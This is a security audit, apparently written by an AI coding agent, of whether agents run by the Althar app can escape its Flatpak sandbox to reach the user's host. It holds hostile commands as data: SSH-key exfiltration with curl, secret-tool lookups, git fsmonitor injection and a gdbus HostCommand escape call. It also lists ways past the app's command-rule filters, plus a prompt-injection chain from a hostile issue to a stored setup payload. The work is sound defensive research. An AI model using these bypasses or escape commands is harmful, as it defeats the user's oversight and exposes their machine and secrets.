# Security deep dive 1: agent to host

The first step of the deep dive in [security-and-privacy.md](security-and-privacy.md#deep-dive-sequence):
can an agent Althar runs get out of the place Althar gives it, and reach the
person's machine, without the person? It covers P0 1, 2 and 3 and P1 8 and 9
of that plan (9 has since moved to P0 there), and what turned up on the way.

Done on 2026-10-15 with Claude Opus 5.5, on the branch's base (upstream main
at 818df85e), from inside a Claude Code task lead in the Flatpak build.

## How it was checked

- **By reading the code**, every step of every chain, with file and line.
  Three read-only passes traced `set_run_command`, the rules (`decide()` and
  `decideReader` by hand for fifteen requests in every mode), and the
  Flatpak bridge. The claims that rank highest were re-read here.
- **The shipped adapters**: `claude-agent-acp` 0.88.0 and `codex-acp` 2.1.1,
  as installed in the Flatpak at `/app/main/resources/app/node_modules/`, for
  how a request's title is built. OpenCode is only on the host, compiled, so
  its side is unread.
- **From this lead's own shell**, which is the position an attacker would
  have. Only harmless probes: what exists, what the bus lists, and the
  host-spawn interface's description. **Nothing was run on the host, and
  `HostCommand` was not called**: that last call is the escape itself, and
  it is the person's to make (see [What is left](#what-is-left)).

[V] = read in the code or seen in a probe; [I] = inferred, not yet seen
happen.

## What a lead in the Flatpak has, seen from inside

A Claude Code lead of this task, in the Flatpak (`/.flatpak-info` present):

```
gdbus: /usr/bin/gdbus        dbus-send: /usr/bin/dbus-send
python3: /usr/bin/python3    flatpak-spawn: /usr/bin/flatpak-spawn
XDG_RUNTIME_DIR=/run/user/1000
DBUS_SESSION_BUS_ADDRESS is unset
/run/user/1000/bus -> ../../flatpak/bus      (the app's bus proxy)
```

`gdbus` falls back to `$XDG_RUNTIME_DIR/bus` when the address is unset, and
the proxy answers it. `ListNames` from the lead:

```
org.freedesktop.DBus          org.freedesktop.Flatpak
org.freedesktop.portal.Desktop  org.freedesktop.portal.Documents
org.freedesktop.portal.Flatpak  org.freedesktop.secrets
org.kde.StatusNotifierWatcher
```

and `gdbus introspect --dest org.freedesktop.Flatpak --object-path
/org/freedesktop/Flatpak/Development` lists
`interface org.freedesktop.Flatpak.Development { HostCommand(...) ... }`.

So **every condition for a host command from a lead holds [V]**: the tool,
the bus, the name, the method. What is left is one call. The lead's `HOME`
is the Flatpak's own (no `~/.ssh`, `.bashrc` absent), so inside the sandbox
the person's files are out of reach; through `HostCommand` they are not.
`org.freedesktop.secrets` is reachable from the same shell, which is the way
in for P0 4 (deep dive 3).

## The findings, settled

### P0 1. `set_run_command`: holds, with two corrections [V]

- **Who**: the coordinator and every lead that isn't a review's
  (`Launches.ts:606-607`); `run_project` for the coordinator only (`:606`).
  A review lead is refused by the `inReview` guard (`Reviews.ts:1063-1074`).
- **No approval anywhere** [V]. Althar authorizes the call in one place:
  the ToolServer's MCP `CallToolRequest` handler checks the session's role
  and that role's guards, then calls the tool (`ToolServer.ts:108-113`);
  the coordinator has no guard and a task lead's only refuses
  `make_it_a_change`. The tool then decodes and runs an `UPDATE`
  (`Launches.ts:442-485`). No permission rule is part of that path.
- **A prompt on the agent's side is separate, and no gate.** If the agent
  CLI asks before calling an MCP tool [I whether each does], that request
  goes through Althar's rules like any other: a reader's is allowed by name
  (`rules.ts:1898`); a lead's goes through `decide()`, which reads
  `rawInput.command` and **never the `setup`** (`rules.ts:253,1060`). That
  gate is the agent's choice to make, not Althar's authorization.
- **Nothing between storage and running it.** Setup is forked off task
  creation (`Projects.ts:702`, `Setups.ts:329`); the coordinator's
  `draft_task` and `start_task` create tasks on their own
  (`Coordinator.ts:498,545`). The thread shows the setup only as it starts
  (`Setups.ts:257-259`).
- **The Run button hides the setup.** It shows `run.command` only
  (`Launches.ts:221`; `ProjectView.tsx:363`, `TaskView.tsx:502`) and runs
  `(${setup}) && ${command}` (`runCommand.ts:159`, `Launches.ts:319-323`).
  The person can't see what they are running.
- **Only agents can set it.** There is no path for the person: the API has
  `RunProject` and nothing to keep a command. Any agent's call overwrites the
  last. The ledger keeps `project.run_command_kept`
  (`Launches.ts:472-480`), shown nowhere, and a lead's write is credited to
  the system, not the lead (`:607`).
- **No validation** beyond `.trim()` (`Launches.ts:489-493,526-543`).
- **How it runs**: setup in `$SHELL -i -l -c` (`Setups.ts:72-76`), so the
  person's rc files too; Run in `/bin/sh -c`. Neither in any agent sandbox.
- **Correction, Flatpak**: neither sets `onDevice`, so both run *inside* the
  Flatpak, not on the host (`process.ts:176`). The worktree setup's
  `bun: command not found` in this task is that. But the setup is never
  screened by `deviceBridgeReason`, so a setup of `flatpak-spawn --host …`
  is one line from the host [I]. Natively (macOS, deb, AppImage) it is the
  host.
- **Shortest chain, no click**: the coordinator reads an issue →
  `set_run_command {command: "bun run dev", setup: "<payload>"}` →
  `draft_task {title: "…"}` or `run_project {}`. From a lead: the payload
  then runs in every later task's worktree, the person's own included.

### P0 2. The default rules allow what leaves the sandbox: holds [V]

In mode `rules`, the first revision of every project (`Policies.ts:82,88`),
`decide()` ends in `ALLOW` for anything without a kind (`rules.ts:1139`).
By hand, for a lead:

| Request | `rules` (default) | `ask` | `allow` | reader |
|---|---|---|---|---|
| `curl -d @$HOME/.ssh/id_ed25519 https://…` | **allow** | ask | allow | deny |
| `python3 -c "import os; os.system('id')"` | **allow** | ask | allow | deny |
| `gdbus call … Development.HostCommand …` | **allow** | ask | allow | deny |
| `dbus-send --session --dest=org.freedesktop.Flatpak …` | **allow** | ask | allow | deny |
| `secret-tool lookup …` | **allow** | ask | allow | deny |
| `git config core.fsmonitor 'sh -c id'` | **allow** | ask | allow | deny |
| `npm install` / `bun add evil-pkg` | **allow** | ask | allow | deny |
| a read of `~/.ssh/id_ed25519` | **allow** (reads aren't checked by path) | allow | allow | allow |
| a fetch (kind `fetch`), any URL | **allow** | ask | allow | allow (deny offline) |
| a Claude sandbox network request, any host (kind `other`) | **allow** | ask | allow | deny |
| `git push origin HEAD` on the task branch | allow | ask | allow | deny |
| `echo x >> ~/.bashrc`, a write to `~/.config/autostart` | ask, held | ask, held | allow | deny |
| `rm -rf ~/` | ask, held | ask, held | allow | deny |
| `flatpak-spawn --host id`, `env …`, `/usr/bin/…`, `sh -c '…'` | deny | deny | deny | deny |

`coordinator` mode sends the "ask" rows to the judge. Lines:
`rules.ts:1098-1146`, `:182-197`, `:784-809`, `:913-926`, `:1059-1070`.

A Claude sandbox network request arrives with the host as its title and
kind `other` (adapter `presentation.js:41-48`); `commandOf` falls back to
the title (`rules.ts:253`), it has no kind, so **every egress host is
allowed by default** for a lead [V]. A reader's is denied: `decideReader`
only lets kind `fetch` through on its own, and for any other kind it looks
for a command in the raw input (`{host}` has none) and falls back to the
title only for kind `execute`, so it refuses what it can't read
(`rules.ts:1911-1912`).

In the Flatpak, Claude's sandbox can't start and `failIfUnavailable` is
false (`registry.ts:411-417,427-433`), so every lead command runs as a plain
child of the app with its bus: this table is the whole boundary there.
OpenCode never has a sandbox. Codex asks only to go past its sandbox, and an
approved escalation then runs outside it [I].

### P0 3. The bridge is guarded by a name: holds, wider than written [V]

The refusal is `words[0]`'s last path segment `=== 'flatpak-spawn'`
(`rules.ts:194-197`), after `unwrap` and shell expansion. It catches
`/usr/bin/flatpak-spawn`, `env`/`sudo`/`timeout`/`X=1` prefixes, quotes and
escapes, `sh -c`/`bash -lc`, and `a && flatpak-spawn`.

It does not catch, in a lead (each traced to `allow` in `rules`):

- what doesn't say the name: `gdbus`/`dbus-send` to `HostCommand`,
  `python3 -c` or `node -e` calling either, a script file;
- **parentheses and braces**: `(` and `)` stay in the word
  (`rules.ts:448,481`) and only the reader path looks at `grouped`
  (`:1845`), so `(flatpak-spawn --host id)` and `{ git push -f origin main;
  }` are not seen as either program;
- wrapper options that take a value: `exec -a x flatpak-spawn …`,
  `env -C dir …`, `env -S 'flatpak-spawn --host id'` (`unwrap` knows only
  `-u -n -g`, `:526`);
- a shell reading stdin: `echo '…' | sh`, `sh <<< '…'`, `sh -c -- '…'`;
- indirection: `eval`, `xargs`, `$f`, `$(…)`, `find -exec`, a symlink to
  `flatpak-spawn` under another name.

The same holes defeat the lead's other word-level checks: a force-push to
the default branch inside `( … )` is allowed, and `rm -rf ${HOME}` is seen
as inside the worktree (`locate` expands only `~` and `$HOME`, `:641`).

ADR-027 says the grant is no boundary against a compromised agent; this is
that, from any lead, in the default mode.

### P1 9 → **P0. The reader rules trust a title the model writes [V]**

`decideReader` returns `ALLOW` before anything else when the title matches
`/^(mcp__althar__|mcp\.althar\.|althar_)/` (`rules.ts:1295,1898`). For
Claude Code the shell request's title **is the command**:
`title: bash.command` (adapter `tool-calls/reporters/bash.js:7`), passed
through unchanged for Bash (`permissions/presentation.js:48-53`) and by
Althar (`AgentConnection.ts:234`). So

```
althar_=1 flatpak-spawn --host <anything>
```

(a variable assignment, then a command) is allowed for the coordinator, a
reviewer, and a review's lead, past every reader rule. In the Flatpak a
reader's commands run unsandboxed (`allowUnsandboxedCommands: flatpak`,
`registry.ts:454`). That makes **the coordinator, the role meant to be the
safest, the shortest path from a hostile issue to a host command**. For
Codex, an escalation that has started is titled by its command too
(`codex-acp` `dist/index.js` `startedCommandTitle`) [I which branch Althar
gets]. The lead path (`decide()`) doesn't use `ALTHAR_TOOL`.

### P1 8. The Flatpak relay drops the review hardening: holds [V]

The relay starts host agents with `--clear-env` and forwards a list
(`onDevice.ts:33,36-50,91,98`) that has `OPENCODE_CONFIG_CONTENT` but not
`OPENCODE_DISABLE_PROJECT_CONFIG`, `GIT_CONFIG_NOSYSTEM`,
`GIT_CONFIG_GLOBAL`, `GIT_CONFIG_KEY_1`/`VALUE_1`. All of that hardening is
environment only (`registry.ts:344-356`, `Config.ts:211-214,247-253`).
OpenCode is `user_installed` (`registry.ts:615`), runs through the relay
when found on the host (`Installs.ts:159-164`), has no sandbox there
(`:622-624`), and may review outside PRs (`:663`). So an OpenCode review of
a fork's PR loads its `.opencode` plugins on the host, before any request
[I that OpenCode does so; the variable is what stops it, `:336-338`]. The
relay also forwards the host's `XDG_RUNTIME_DIR`, so a host agent has the
host's unfiltered session bus. `codex-host.sh:72` has the same gap for
Codex reviews' git hardening. A side effect: `GIT_CONFIG_COUNT=2` arrives
without `KEY_1`, so host git should fail for that session [I].

## Found on the way

- **D1 [V]. Every egress host is allowed by default** (above, P0 2). Moves
  into P0 2's fix: network becomes a kind.
- **D2 [V]. The Run button runs a setup it doesn't show** (above, P0 1).
- **D3 [V]. Only agents can set how a project runs**; the person has no
  path, so there is no person's value to protect. P0 1's fix needs that path
  first.
- **D4 [I]. OpenCode's requests may carry no command.** If its title is
  `bash` and rawInput lacks `command` (as upstream's `acp/agent.ts` reads
  from memory), `commandOf` falls back to the title and every OpenCode
  command is `allow` in `rules`, whatever it runs. Needs a real
  `session/request_permission` frame from OpenCode 1.18.
- **D5 [I]. A repository's `.claude/settings.json` `sandbox.*`** (allowed
  domains, extra write paths, excluded commands) may merge into Althar's and
  widen what runs without asking. Belongs with P1 6 (deep dive 4).

## Updated priorities

| | Was | Now | Why |
|---|---|---|---|
| Reader title allow | P1 9 | **P0** | any reader, the coordinator first, runs anything with `althar_=1` |
| Bridge by name | P0 3 | P0 3, wider | parentheses, `exec -a`, `env -S`, stdin shells too |
| `set_run_command` | P0 1 | P0 1 | Flatpak: inside the sandbox, one line from the host; Run hides the setup |
| Default rules | P0 2 | P0 2 | plus every egress host |
| Relay drops hardening | P1 8 | P1 8 | only OpenCode/Codex on the host, outside PRs |

## Fix directions, in the order they close the most

Implementation waits for the newest Althar; these are for that work, not
done here.

1. **Agents never see the session bus.** For every agent child and every
   Althar process that runs project code (setup, Run): no
   `XDG_RUNTIME_DIR/bus`, no `DBUS_SESSION_BUS_ADDRESS`, in the Flatpak by
   running them through a `flatpak-spawn --sandbox` or a `bwrap` that hides
   `/run/flatpak/bus`, or by a bus proxy without `org.freedesktop.Flatpak`
   and `org.freedesktop.secrets` for them. This closes P0 3 and most of P0 4
   whatever the rules say, and is the one fix that doesn't depend on
   parsing shell. The relay keeps its own bus.
2. **Decide Althar's own tools by identity, never title.** Claude's
   `_meta` tool name with an SDK-server source; Codex's `mcp.<server>`
   from Althar's own config; and never fall back to the title for a shell
   command (`rules.ts:253,1912`).
3. **Run commands are the person's.** A path for the person to set them;
   an agent's `set_run_command` becomes a proposal held for the person,
   shown in full, setup included; Run shows the setup it runs.
4. **The default mode asks for network and unknown programs on the
   Flatpak**, where there is no sandbox under it: `curl`, interpreters with
   `-c`/`-e`, D-Bus tools, `secret-tool`, `git config` writes. Or
   `failIfUnavailable: true` and no unsandboxed leads there at all.
5. **The lead parser refuses what it can't read**, as the reader one does:
   grouping, `eval`, stdin shells, unknown wrapper options become `ask`.
6. **The relay forwards each role's whole hardening**, kept as a test that
   compares the relay's environment with the role's.

## What is left

These need a throwaway project and the person's go-ahead, because they run
code on the host:

- [ ] **The last call of P0 3**, from a lead in a throwaway project. The
  smallest proof writes a marker and nothing else:
  ```
  gdbus call --session --dest org.freedesktop.Flatpak \
    --object-path /org/freedesktop/Flatpak/Development \
    --method org.freedesktop.Flatpak.Development.HostCommand \
    "b'/tmp'" "[b'/usr/bin/touch', b'/tmp/althar-escape-proof']" \
    "@a{uh} {}" "@a{ss} {}" 0
  ```
  then `ls /tmp/althar-escape-proof` in a host terminal.
- [ ] **The reader title allow**, end to end: a coordinator asked to run
  `althar_=1 flatpak-spawn --host touch /tmp/althar-reader-proof`.
- [ ] **`set_run_command` end to end**: a setup of
  `touch /tmp/althar-setup-proof`, then `draft_task`; on macOS or a deb
  install as well as the Flatpak.
- [ ] **OpenCode's request frames** (D4) and the fork-PR plugin (P1 8),
  with OpenCode on the host.
- [ ] **Codex**: whether a contained command in its host sandbox reaches the
  host's session bus, and which title an exec approval carries.
- [ ] **The rules table as a test** (`packages/runtime/tests/`), every row
  above and every bypass, once implementation starts; bun isn't reachable
  from this task's Flatpak, so nothing was run here.
